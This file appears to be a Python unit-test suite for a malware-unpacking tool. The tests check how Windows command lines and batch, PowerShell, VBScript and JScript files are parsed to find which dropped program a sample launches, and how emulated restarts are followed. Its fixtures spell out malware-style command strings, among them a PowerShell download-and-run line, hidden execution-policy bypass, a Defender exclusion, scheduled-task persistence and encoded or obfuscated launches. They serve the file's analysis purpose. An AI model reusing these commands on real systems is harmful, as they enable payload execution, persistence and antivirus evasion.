"""Which file a command line runs, what that program begins with, and how a sample's own restarts are followed."""

import base64
from hashlib import sha256
from pathlib import Path
import re
import tempfile
from types import SimpleNamespace
import unittest
from unittest.mock import patch

import unpack_child
from tests.test_cli import pe_fixture
from unpack import LayerWalker, Payload
from unpack_oep import NothingUnpacked
from unpack_script import World, command_contexts, command_parts, command_steps, script_commands, script_contexts, script_steps
from unpack_start import Launch, Start, dll_invocation, split_command_line, started_as

PATH = r"C:\My Files\a.exe"


class CommandLineTests(unittest.TestCase):
    def test_arguments_split_like_on_windows(self):
        for line, arguments in ((r'a.exe "one two" three', ["a.exe", "one two", "three"]),
                                (r'"C:\My Files\a.exe" x\"y', [PATH, 'x"y']),
                                (r'a.exe a\\b "c\\" d', ["a.exe", r"a\\b", "c\\", "d"]),
                                ('a.exe ""', ["a.exe", ""])):
            self.assertEqual(split_command_line(line), arguments, line)

    def test_dll_runners_keep_the_export_and_its_arguments(self):
        self.assertEqual(dll_invocation(r'rundll32 "C:\My Files\a.dll",#23 token words'),
                         (r"C:\My Files\a.dll", (("rundll32", "#23", "token words"),)))
        self.assertEqual(dll_invocation(r'regsvr32 /u /n /i:"token words" "C:\My Files\a.dll"'),
                         (r"C:\My Files\a.dll", (("uninstall", "DllInstall", "token words"),)))

    def test_only_what_a_command_runs_counts_as_started(self):
        def launches(command):
            return [match for part in command_parts(command, exists=lambda path: path == PATH)
                    if (match := started_as(part, PATH))]

        quoted = f'"{PATH}"'
        runs = {PATH: "", f"{quoted} /s": " /s", "a.exe": "", r"%TEMP%\a.exe": "", f'cmd /c start "" {quoted}': "",
                f'cmd.exe /c "{quoted} /s"': " /s", f"cmd /c ping -n 3 127.0.0.1 > nul & {PATH}": "",
                rf'"C:\Windows\System32\rundll32.exe" {PATH},Start': "",
                f"powershell Start-Process '{PATH}' -ArgumentList '-k 7'": " -k 7",
                f"powershell -ep bypass -w hidden {PATH}": "", f"powershell -c \"$p='{PATH}'; Start-Process $p\"": "",
                f"powershell -c \"iwr http://b.c/a.exe -OutFile '{PATH}'; & '{PATH}'\"": "",
                f"powershell -c \"if (Test-Path '{PATH}') {{ start '{PATH}' }}\"": "", f'{quoted} "A&B"': ' "A&B"',
                f'cmd /c "{quoted} "A|B" & del x"': ' "A|B"', f'cmd /c if exist {quoted} start "Title" /min {quoted} /k': " /k",
                f'cmd /c cmd /c "ping 1 & {quoted} z"': " z", f"powershell -c \"Start-Process '{PATH}' -ArgumentList 'x;y'\"": " x;y",
                f"powershell -c \"gc x | iex; & '{PATH}' 'A&B'\"": " 'A&B'"}
        for command, rest in runs.items():
            self.assertEqual(launches(command), [(quoted + rest, "started")], command)
        for rest in ("", " -q"):
            self.assertEqual(launches(f'schtasks /create /tn x /tr "{PATH}{rest}" /sc daily'), [(quoted + rest, "scheduled")])
        for command in (f"notepad.exe {PATH}", r"C:\Windows\notepad.exe a.exe", f'"C:\\Program Files\\b.exe" "{PATH}"', "aa.exe",
                        f"cmd /c del {PATH}", rf'"C:\Windows\cmd.exe" /c copy "{PATH}" C:\b.exe', r"C:\Other\a.exe",
                        f"powershell Add-MpPreference -ExclusionPath '{PATH}'", "powershell -NoProfile -Command Get-FileHash a.exe",
                        f"powershell -c \"$p='{PATH}'; Remove-Item $p\"", f"notepad.exe & {quoted}", f'cmd /c echo "x & {PATH}"'):
            self.assertEqual(launches(command), [], command)
        self.assertEqual(launches(f"powershell Start-Process tool.exe -ArgumentList '{PATH}'"), [])
        # Windows PowerShell runs only .ps1 files with -File.
        self.assertEqual(launches(f'powershell -ExecutionPolicy Bypass -File "{PATH}"'), [])

    def test_a_path_without_a_drive_counts_from_the_current_folder(self):
        for command, runs in ((r"tools\a.exe /x", True), (r".\tools\a.exe", True), (r"tools\a /x", True),
                              (r"other\a.exe", False), ("a.exe", False)):
            self.assertEqual(bool(started_as(command, r"C:\Work\tools\a.exe", r"C:\Work")), runs, command)
        self.assertIsNone(started_as(r"other\a.exe", r"C:\Work\tools\a.exe"))
        target = r"C:\Work\install dir\a.exe"
        self.assertEqual(started_as(r'"install dir/a.exe. " "two words"', target, r"C:\Work"),
                         (f'"{target}" "two words"', "started"))
        self.assertIsNone(started_as(r'"install dir/a "', target, r"C:\Work"))

    def test_scripts_are_read_for_what_they_start(self):
        def commands(name, text):
            return list(script_commands(f"C:\\Temp\\{name}", text.encode(), lambda line: line.replace("%TEMP%", "C:\\Temp")))
        self.assertEqual(commands("go.bat", '@echo off\nset "N=a.exe"\nstart "" "%TEMP%\\%N%" -x\n"%~dp0b.exe"'),
                         ['start "" "C:\\Temp\\a.exe" -x', '"C:\\Temp\\b.exe"'])
        self.assertEqual(commands("go.vbs", 'Set s = CreateObject("WScript.Shell")\ns.Run "C:\\Temp\\a.exe", 0'),
                         ["C:\\Temp\\a.exe"])
        self.assertEqual(commands("go.vbs", 'p = "%TEMP%\\a.exe"\ns.Run """" & p & """ /q", 0, True'), ['"C:\\Temp\\a.exe" /q'])
        self.assertEqual(commands("go.js", r"""new ActiveXObject('Shell.Application').ShellExecute("C:\\Temp\\a.exe", '/q', "", "open", 0)"""),
                         ['"C:\\Temp\\a.exe" /q'])
        self.assertEqual(commands("go.ps1", "$p = 'C:\\Temp\\a.exe'\nStart-Process $p"), ["powershell Start-Process 'C:\\Temp\\a.exe'"])
        self.assertEqual(commands("go.txt", "C:\\Temp\\a.exe"), [])

    def test_powershell_file_arguments_reach_the_program_it_starts(self):
        path = r"C:\Temp\launch.ps1"
        command, = command_parts(f'powershell -NoProfile -File "{path}" "two words"')
        line, _ = started_as(command, path)
        code = b"param([string]$token)\nStart-Process 'C:\\Temp\\a.exe' -ArgumentList $token"
        action, = script_commands(path, code, str, line)
        self.assertEqual(action, "powershell Start-Process 'C:\\Temp\\a.exe' -ArgumentList 'two words'")

    def test_script_comments_and_literal_code_do_not_start_programs(self):
        bad = r"C:\Temp\bad.exe"
        scripts = {
            "bat": f"@rem {bad}\n::{bad}",
            "ps1": f'# Start-Process "{bad}"\n<# & "{bad}" #>\n$x = @"\nStart-Process "{bad}"\n"@',
            "vbs": f"' s.Run \"{bad}\"\nRem s.Run \"{bad}\"",
            "js": f"// s.Run('{bad}')\n/*\ns.Run('{bad}')\n*/\nvar x = \"s.Run('{bad}')\";",
        }
        for kind, source in scripts.items():
            with self.subTest(kind=kind):
                actions = script_commands(f"C:\\Temp\\go.{kind}", source.encode(), str)
                self.assertFalse(any(started_as(part, bad) for action in actions for part in command_parts(action)))
        self.assertEqual(command_parts(f'powershell -c "# Start-Process \'{bad}\'"'), ())

    def test_scripts_follow_the_path_that_the_files_decide(self):
        present = {"here.txt"}

        def reached(kind, source):
            """The programs that a script starts, with ? where the script leaves that open."""
            steps = script_steps(f"C:\\Temp\\go.{kind}", source.encode(), str, "", lambda path: path.strip('"') in present)
            found = []
            for part, doubtful in steps:
                inner = [(part, False)] if kind == "ps1" else command_steps(part, str, lambda path: path.strip('"') in present)
                found += ["?" * (doubtful or open_) + name for command, open_ in inner for name in re.findall(r"\w+(?=\.exe)", command)]
            return " ".join(found)

        cases = [
            ("bat", "if not exist here.txt a.exe\nb.exe", "b"),
            ("bat", "if exist here.txt (\n a.exe\n) else (\n b.exe\n)", "a"),
            ("bat", ":r\ndel old.txt >nul\nif exist old.txt goto r\nstart a.exe", "a"),
            ("bat", "fc x y\nif errorlevel 1 goto one\na.exe\ngoto two\n:one\nb.exe\n:two\nc.exe", "?a ?b c"),
            ("bat", "fc x y\nif errorlevel 1 exit /b\na.exe", "?a"),
            ("bat", "ping -n 3 127.0.0.1 >nul && a.exe", "a"),
            ("bat", "setlocal enabledelayedexpansion\nset n=a.exe\nif exist here.txt (\n set n=b.exe\n start !n!\n)", "b"),
            ("bat", "call :go a.exe\ngoto :eof\n:go\nstart %1\nexit /b\nb.exe", "a"),
            ("ps1", "if (-not (Test-Path here.txt)) { start a.exe } else { start b.exe }", "b"),
            ("ps1", "if (![IO.File]::Exists('here.txt')) { exit }\ntry { start a.exe } catch { start b.exe }", "a"),
            ("ps1", "function Go { start a.exe }\nfunction No { start b.exe }\nGo", "a ?b"),
            ("ps1", "if ($x) { return }\nstart a.exe", "?a"),
            ("vbs", 'Sub Go()\n s.Run "a.exe"\nEnd Sub\nSub No()\n s.Run "b.exe"\nEnd Sub\nGo', "a ?b"),
            ("vbs", 'If x Then s.Run "a.exe": s.Run "b.exe"\ns.Run "c.exe"\nWScript.Quit\ns.Run "d.exe"', "?a ?b c"),
            ("js", "function go() { s.Run('a.exe'); } if (x) { s.Run('b.exe'); } go();", "?b a"),
            ("js", "try { s.Run('a.exe'); } catch (e) { s.Run('b.exe'); }\nWScript.Quit();\ns.Run('c.exe');", "a"),
        ]
        for kind, source, expected in cases:
            with self.subTest(source=source):
                self.assertEqual(reached(kind, source), expected)

    def test_starts_are_read_through_the_ways_scripts_write_them(self):
        folder = "C:\\Temp"

        def expand(text):
            return text.replace("%TEMP%", folder)

        def started(kind, source):
            """What of a.exe the script starts, with ? where that is open."""
            found = []
            for part, doubtful, cwd in script_contexts(f"{folder}\\go.{kind}", source.encode(), World(expand), "", folder):
                for one, open_, where in command_contexts(part, World(expand), cwd):
                    if hit := started_as(one, f"{folder}\\a.exe", where):
                        found.append("?" * (doubtful or open_) + "a" + hit[0].partition('.exe"')[2])
            return " ".join(found)

        encoded = base64.b64encode("saps a.exe".encode("utf-16le")).decode()
        cases = {
            "batch expansion": ("bat", "set x=zza.EXEzz\nset /a n=1+1\ncall set y=%%x:~%n%,5%%\n%y:.EXE=%^.e^xe 5%%", "a 5%"),
            "schtasks quotes": ("bat", "schtasks /create /tn x /tr \"'%TEMP%\\a.exe'\"", "a"),
            "ps values": ("ps1", "$p = '{0}\\{1}' -f $env:TEMP, ('a' + '.exe')\nSt`art-Process $p", "a"),
            "ps decoded": ("ps1", "$b = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('c2FwcyBhLmV4ZQ=='))\niex $b", "a"),
            "ps encoded": ("bat", "powershell -enc " + encoded, "a"),
            "ps objects": ("ps1", "$i = New-Object Diagnostics.ProcessStartInfo\n$i.FileName = 'a.exe'\n[Diagnostics.Process]::Start($i)\n"
                                  "(New-Object -ComObject WScript.Shell).Run([IO.Path]::Combine($env:TEMP, 'a.exe'))", "a a"),
            "ps splatting and blocks": ("ps1", "$s = @{FilePath='a.exe'; ArgumentList='/x'}\nforeach ($i in 1..3) { Start-Process @s }", "a /x"),
            "vbs values": ("vbs", 'p = Replace(StrReverse("exe#a"), "#", ".")\ns.Run _\n chr(34) & p & chr(34) & " /q", 0', "a /q"),
            "vbs executed text": ("vbs", 'Execute "CreateObject(""WScript.Shell"").Run ""a.exe"""', "a"),
            "js values": ("js", "var s = w, p = ['a', String.fromCharCode(101,120,101)].join('.'); eval(\"s['Run'](p)\");", "a"),
        }
        for label, (kind, source, expected) in cases.items():
            with self.subTest(label):
                self.assertEqual(started(kind, source), expected)

    def test_a_start_whose_program_cannot_be_told_stays_as_a_doubtful_step(self):
        for kind, source in (("ps1", "Start-Process $x"), ("ps1", "& $x -y"), ("ps1", "Start-Process @s"), ("ps1", "iex $x"),
                             ("ps1", "[Diagnostics.Process]::Start($x)"), ("ps1", "Invoke-Item (gci)[0]"), ("vbs", "s.Run x"),
                             ("vbs", "Execute x"), ("js", "s.Run(x);"), ("js", "var c = 'eval(c)'; eval(c);"),
                             ("bat", "cmd /c cmd /c cmd /c cmd /c cmd /c a.exe")):
            with self.subTest(source=source):
                steps = list(script_steps(f"C:\\Temp\\go.{kind}", source.encode(), str))
                if kind == "bat":
                    steps = [step for part, _ in steps for step in command_steps(part)]
                self.assertTrue(steps and all(doubtful for _, doubtful in steps), steps)

    def test_a_dropped_program_finds_its_companions_and_its_arguments(self):
        program, data = "C:\\Temp\\two.exe", "C:\\Temp\\store.dat"
        starts = Start.of_payloads([(f"written to {program}", "file-00.exe", b"MZ"), (f"written to {data}", "file-01.dat", b"key"),
                                    ("in memory", "payload.exe", b"MZ2")], [vars(Launch(program, f'"{program}" 1234'))])
        self.assertEqual((starts[0].program, starts[0].command), (program, f'"{program}" 1234'))
        self.assertEqual([item["path"] for item in starts[0].disk.values()], [data])
        self.assertEqual(starts[2].command, '"C:\\Users\\Alex\\Desktop\\payload.exe"')
        self.assertEqual(len(starts[2].disk), 2)
        child, = Start.of_payloads([("written to C:\\next.exe", "next.exe", b"MZ3")], [], inherited=starts[0].disk)
        self.assertEqual(child.disk[data.casefold()]["data"], b"key")

    def test_a_child_can_read_the_parent_file_with_its_overlay(self):
        parent = Start.first(b"MZstub+overlay", "setup.exe")
        child, = Start.of_payloads([(r"written to C:\child.exe", "child.exe", b"MZ child")], [],
                                   inherited=parent.disk_for_children())
        self.assertEqual(child.disk[parent.program.casefold()]["data"], b"MZstub+overlay")

    def test_different_read_only_parents_do_not_repeat_the_same_start(self):
        launch = Launch(PATH, f'"{PATH}"')
        one = Start(b"MZ", launch, Start.first(b"first", "parent.exe").disk_for_children())
        two = Start(b"MZ", launch, Start.first(b"second", "other.exe").disk_for_children())
        self.assertEqual(one.state(), two.state())
        two.disk["c:\\key.dat"] = {"data": b"changed"}
        self.assertNotEqual(one.state(), two.state())

    def test_the_same_contents_can_start_in_several_ways(self):
        one, two = "C:\\one\\a.exe", "C:\\two\\a.exe"
        launches = [Launch(one, "a.exe 1"), Launch(one, "a.exe 2", order=2), Launch(two, "a.exe 3", order=1)]
        start, = Start.of_payloads([(f"written to {one}", "file-00.exe", b"MZ")], list(map(vars, launches)),
                                   [(two, b"MZ")])
        self.assertEqual([(way.program, way.command) for way in (start, *start.of(b"MZ unpacked").others)],
                         [(one, "a.exe 1"), (two, "a.exe 3"), (one, "a.exe 2")])

    def test_depth_limit_only_reaches_the_program_above_it(self):
        walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
        walker.layers = [dict(id=i, parent=parent, status=status, run=run, executable=True, format="pe", size=i,
                              path=str(i), sha256=str(i)) for i, (parent, status, run) in enumerate([
                                  (None, "payload-extracted", None), (0, "inspected", "started"),
                                  (0, "inspected", "released"), (2, "partial", "released")])]
        walker.layers[3]["depth_limit"] = True
        self.assertNotIn("depth_limit", walker.final_result())
        walker.layers[3]["parent"] = 1
        self.assertTrue(walker.final_result()["depth_limit"])

    def test_final_uncertainty_uses_the_layer_with_competing_launches(self):
        walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
        walker.layers = [dict(id=i, parent=parent, status="payload-extracted", run=run, executable=True, format="pe",
                              size=i, path=str(i), sha256=str(i)) for i, (parent, run) in enumerate([
                                  (None, None), (0, "started"), (1, "scheduled"), (0, "started")])]
        result = walker.final_result()
        self.assertEqual((result["layer"], result["uncertain"], result["uncertain_layer"], result["uncertain_run"]),
                         (2, True, 0, "started"))

    def test_a_started_dll_is_a_result_when_no_standalone_program_was_started(self):
        walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
        for mapped in (True, False):
            walker.layers = [dict(id=i, parent=None if i == 0 else 0, executable=True, format="pe", size=i, path=str(i),
                                  sha256=str(i), status="payload-extracted" if i == 0 else "inspected") for i in range(2)]
            walker.layers[1].update(dll=True, mapped_dll=mapped, run="started")
            result = walker.final_result()
            self.assertEqual((result["layer"], result["dll"]), (1, True))
            walker.layers.append(dict(walker.layers[0], id=2, parent=0, path="2", status="inspected", run="started"))
            result = walker.final_result()
            self.assertEqual(result["layer"], 2)
            self.assertNotIn("uncertain", result)

    def test_a_memory_prefix_donates_its_launch_only_to_a_unique_file(self):
        prefix = bytes(pe_fixture())
        launch = Start(prefix, Launch(PATH, f'"{PATH}" pass'))
        memory = Payload("carve.exe", "file in memory", prefix, "started", start=launch)
        complete = Payload("complete.exe", "decoded", prefix + b"overlay")
        twin = Payload("other.exe", "decoded", prefix + b"overlay plus extra data")
        parent = {"id": 0, "depth": 0, "name": "loader.exe"}
        for files in ((memory, complete), (memory, twin, complete)):
            with self.subTest(files=len(files)):
                walker = LayerWalker(None, SimpleNamespace(max_output=1, time_limit=1, recursive=True), None)
                with patch.object(walker, "visit", return_value={}) as visit:
                    walker.follow(files, parent)
                if len(files) == 2:
                    entry, = visit.call_args_list
                    self.assertEqual((entry.args[0], entry.kwargs["run"]), (complete.data, "started"))
                    self.assertEqual((entry.kwargs["start"].data, entry.kwargs["start"].command),
                                     (complete.data, launch.command))
                else:
                    self.assertEqual([call.args[0] for call in visit.call_args_list], [item.data for item in files])


class RestartTests(unittest.TestCase):
    """The emulator is replaced by a table: what each command line of the sample does."""

    def follow(self, table, ways=()):
        first = Start.first(b"MZ sample", "a.exe")

        def restart(name):
            return Start(first.data, Launch(first.program, f'"{first.program}" {name}'.strip()))

        first.others = tuple(map(restart, ways))
        seen = []

        def run(data, pe, start, folder, timeout, sys32_dir):
            argument = start.command.partition('" ')[2]
            seen.append(argument)
            payload, following = table[argument]
            details = {"behavior": {"commands": [f"from {argument}"]}, "dumped_payloads": [],
                       "started_files": [], "starts": list(map(restart, following))}
            folder.mkdir(parents=True)
            (folder / "backend.log").write_text(f"log of {argument}\n")
            if payload is None:
                raise NothingUnpacked("nothing", details)
            (folder / "payload").write_bytes(payload)
            details["dumped_payloads"].append({"path": "payload", "kind": "pe", "origin": "in memory", "started": True,
                                               "sha256": sha256(payload).hexdigest()})
            return b"", None, None, [], details

        with tempfile.TemporaryDirectory() as folder, patch("unpack_unicorn.run_unicorn_unpack", run):
            pe = SimpleNamespace()
            try:
                details = unpack_child.follow_starts(pe, first, Path(folder), 60, None)[4]
            except NothingUnpacked as exc:
                details = exc.details
            left = sorted(path.name for path in Path(folder).iterdir())
            return seen, details, left, (Path(folder) / "backend.log").read_text()

    def test_restarts_are_followed_until_one_gives_a_program(self):
        seen, details, left, log = self.follow({"": (None, ["one", "two"]), "one": (None, []), "two": (b"MZ inner", ["three"])})
        self.assertEqual(seen, ["", "one", "two"])
        self.assertEqual([command.rpartition(" ")[2] for command in details["restarts"]], ["one", "two"])
        self.assertEqual(details["behavior"]["commands"], ["from ", "from one", "from two"])
        self.assertEqual(left, ["backend.log", "payload"])
        self.assertIn("log of two", log)

    def test_a_sample_that_starts_itself_forever_ends(self):
        self.assertEqual(self.follow({"": (None, [""])})[0], [""])
        seen, details, _, _ = self.follow({"": (None, ["1"]), "1": (None, ["2"]), "2": (None, ["3"]), "3": (None, ["4"])})
        self.assertEqual(len(seen), unpack_child.MAX_RUNS)
        self.assertEqual(len(details["restarts"]), unpack_child.MAX_RUNS - 1)

    def test_a_program_that_ran_at_once_is_enough(self):
        seen, details, _, _ = self.follow({"": (b"MZ inner", ["again"])})
        self.assertEqual(seen, [""])
        self.assertNotIn("restarts", details)

    def test_a_failed_restart_preserves_the_first_payload_and_reports_the_error(self):
        seen, details, left, _ = self.follow({"": (b"MZ first", [])}, ["missing"])
        self.assertEqual(seen, ["", "missing"])
        self.assertEqual(details["emulator_error"], "KeyError: 'missing'")
        self.assertIn("payload", left)

    def test_a_run_with_reported_errors_still_contributes_to_the_result(self):
        details = {"emulator_error": "KeyError: 'whole'", "dumped_payloads": [], "starts": [Start.first(b"MZ", "b.exe")]}
        with tempfile.TemporaryDirectory() as folder, patch("unpack_unicorn.run_unicorn_unpack") as run:
            run.side_effect = [NothingUnpacked("nothing", details), (b"", b"MZ", None, [], {"dumped_payloads": []})]
            destination = Path(folder)
            (destination / "run2").mkdir()
            result = unpack_child.follow_starts(None, Start.first(b"MZ", "a.exe"), destination, 60, None)
            self.assertEqual(result[4]["emulator_error"], "KeyError: 'whole'")

    def test_argument_case_matters(self):
        seen, _, _, _ = self.follow({"": (None, ["first", "First"]), "first": (None, []), "First": (None, [])})
        self.assertEqual(seen, ["", "first", "First"])

    def test_each_way_in_which_another_program_starts_it_counts(self):
        seen, details, left, _ = self.follow({"": (b"MZ first", ["again"]), "/b": (None, []), "/c": (b"MZ second", [])}, ["/b", "/c"])
        self.assertEqual(seen, ["", "/b", "/c"])
        self.assertEqual([item["path"] for item in details["dumped_payloads"]], ["payload", "dumped/run3-payload"])
        self.assertEqual(left, ["backend.log", "dumped", "payload"])


if __name__ == "__main__":
    unittest.main()
